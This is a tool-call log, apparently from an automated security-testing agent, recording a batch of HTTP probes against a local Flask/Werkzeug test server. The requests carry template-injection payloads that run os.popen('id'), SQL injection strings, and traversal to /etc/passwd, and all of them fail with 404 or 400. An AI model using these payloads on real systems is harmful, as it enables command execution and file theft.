# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-10
- **Call ID**: 3KUgqT5JKtoXdgnblWIx28TE8i1

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32788
concurrent: 10
delay-seconds: 0
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxMDAzMn0.asnRZg.ShOkx80s8IEU7dwZIOTJ1tYhqjU'
https: auto
max-body-size: 4096
method: GET
paths: |-
    /dashboard/{{config}}
    /dashboard/{{self.__init__.__globals__['os'].popen('id').read()}}
    /dashboard/{{ request.application.__globals__['os'].popen('id').read() }}
    /dashboard?id=' OR '1'='1
    /dashboard?id=1 UNION SELECT 1--
    /dashboard/{{''.__class__.__mro__[1].__subclasses__()}}
    /dashboard/api/admin
    /dashboard/auth/login
    /dashboard/settings
    /dashboard/profile
    /dashboard/static/js/app.js
    /dashboard/../app.py
    /dashboard/../../etc/passwd
    /dashboard/test
    /dashboard/debug
    /dashboard/config.json
redirect-times: 3
timeout: 15
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 16
[info] Concurrency: 10, Delay: 0.00s, Timeout: 15s
[info] Starting concurrent batch requests...
[info] [5/16] /dashboard?id=1 UNION SELECT 1-- -> Status: 400, Size: 536 bytes
[info] [1/16] /dashboard/{{config}} -> Status: 404, Size: 207 bytes
[info] [4/16] /dashboard?id=' OR '1'='1 -> Status: 400, Size: 529 bytes
[info] [2/16] /dashboard/{{self.__init__.__globals__['os'].popen('id').read()}} -> Status: 404, Size: 207 bytes
[info] [10/16] /dashboard/profile -> Status: 404, Size: 207 bytes
[info] [6/16] /dashboard/{{''.__class__.__mro__[1].__subclasses__()}} -> Status: 404, Size: 207 bytes
[info] [3/16] /dashboard/{{ request.application.__globals__['os'].popen('id').read() }} -> Status: 404, Size: 207 bytes
[info] [7/16] /dashboard/api/admin -> Status: 404, Size: 207 bytes
[info] [11/16] /dashboard/static/js/app.js -> Status: 404, Size: 207 bytes
[info] [9/16] /dashboard/settings -> Status: 404, Size: 207 bytes
[info] [8/16] /dashboard/auth/login -> Status: 404, Size: 207 bytes
[info] [12/16] /dashboard/../app.py -> Status: 404, Size: 207 bytes
[info] [13/16] /dashboard/../../etc/passwd -> Status: 404, Size: 207 bytes
[info] [15/16] /dashboard/debug -> Status: 404, Size: 207 bytes
[info] [16/16] /dashboard/config.json -> Status: 404, Size: 207 bytes
[info] [14/16] /dashboard/test -> Status: 404, Size: 207 bytes
[info] === Batch Request Summary ===
[info] Total: 16, Success: 16, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1021335033.txt
[info] === Batch HTTP Request Results ===
Total Requests: 16
Successful: 16
Filtered: 0
Errors: 0

--- Request #5 ---
Path: /dashboard?id=1 UNION SELECT 1--
Status: 400
Size: 536 bytes
HTTPS: false
Response:
HTTP/1.1 400 Bad request syntax ('GET /dashboard?id=1 UNION SELECT 1-- HTTP/1.1')
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 07 Dec 2026 07:35:50 GMT
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 536

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 4.01//EN"
        "http://www.w3.org/TR/html4/strict.dtd">
<html>
    <head>
        <meta http-equiv="Content-Type" content="text/html;charset=utf-8">
        <title>Error response</title>
    </head>
    <body>
        <h1>Error response</h1>
        <p>Error code: 400</p>
        <p>Message: Bad request syntax ('GET /dashboard?id=1 UNION SELECT 1-- HTTP/1.1').</p>
        <p>Error code explanation: HTTPStatus.BAD_REQUEST - Bad request syntax or unsupported method.</p>
    </body>
</html>


--- Request #1 ---
Path: /dashboard/{{config}}
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 07 Dec 2026 07:35:50 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #4 ---
Path: /dashboard?id=' OR '1'='1
Status: 400
Size: 529 bytes
HTTPS: false
Response:
HTTP/1.1 400 Bad request syntax ("GET /dashboard?id=' OR '1'='1 HTTP/1.1")
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 07 Dec 2026 07:35:50 GMT
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 529

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 4.01//EN"
        "http://www.w3.org/TR/html4/strict.dtd">
<html>
    <head>
        <meta http-equiv="Content-Type" content="text/html;charset=utf-8">
        <title>Error response</title>
    </head>
    <body>
        <h1>Error response</h1>
        <p>Error code: 400</p>
        <p>Message: Bad request syntax ("GET /dashboard?id=' OR '1'='1 HTTP/1.1").</p>
        <p>Error code explanation: HTTPStatus.BAD_REQUEST - Bad request syntax or unsupported method.</p>
    </body>
</html>


--- Request #2 ---
Path: /dashboard/{{self.__init__.__globals__['os'].popen('id').read()}}
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 07 Dec 2026 07:35:50 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #10 ---
Path: /dashboard/profile
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 07 Dec 2026 07:35:50 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #6 ---
Path: /dashboard/{{''.__class__.__mro__[1].__subclasses__()}}
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 07 Dec 2026 07:35:50 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #3 ---
Path: /dashboard/{{ request.application.__globals__['os'].popen('id').read() }}
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 07 Dec 2026 07:35:50 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #7 ---
Path: /dashboard/api/admin
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 07 Dec 2026 07:35:50 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #9 ---
Path: /dashboard/settings
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 07 Dec 2026 07:35:50 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #11 ---
Path: /dashboard/static/js/app.js
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 07 Dec 2026 07:35:50 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #8 ---
Path: /dashboard/auth/login
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 07 Dec 2026 07:35:50 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #12 ---
Path: /dashboard/../app.py
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 07 Dec 2026 07:35:50 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #13 ---
Path: /dashboard/../../etc/passwd
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 07 Dec 2026 07:35:50 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #15 ---
Path: /dashboard/debug
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 07 Dec 2026 07:35:50 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #16 ---
Path: /dashboard/config.json
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 07 Dec 2026 07:35:50 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #14 ---
Path: /dashboard/test
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 07 Dec 2026 07:35:50 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 5      /dashboard?id=1 UNION SELECT 1--                   400      536       
[info] 1      /dashboard/{{config}}                              404      207       
[info] 4      /dashboard?id=' OR '1'='1                          400      529       
[info] 2      /dashboard/{{self.__init__.__globals__['os']....   404      207       
[info] 10     /dashboard/profile                                 404      207       
[info] 6      /dashboard/{{''.__class__.__mro__[1].__subcla...   404      207       
[info] 3      /dashboard/{{ request.application.__globals__...   404      207       
[info] 7      /dashboard/api/admin                               404      207       
[info] 9      /dashboard/settings                                404      207       
[info] 11     /dashboard/static/js/app.js                        404      207       
[info] 8      /dashboard/auth/login                              404      207       
[info] 12     /dashboard/../app.py                               404      207       
[info] 13     /dashboard/../../etc/passwd                        404      207       
[info] 15     /dashboard/debug                                   404      207       
[info] 16     /dashboard/config.json                             404      207       
[info] 14     /dashboard/test                                    404      207       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
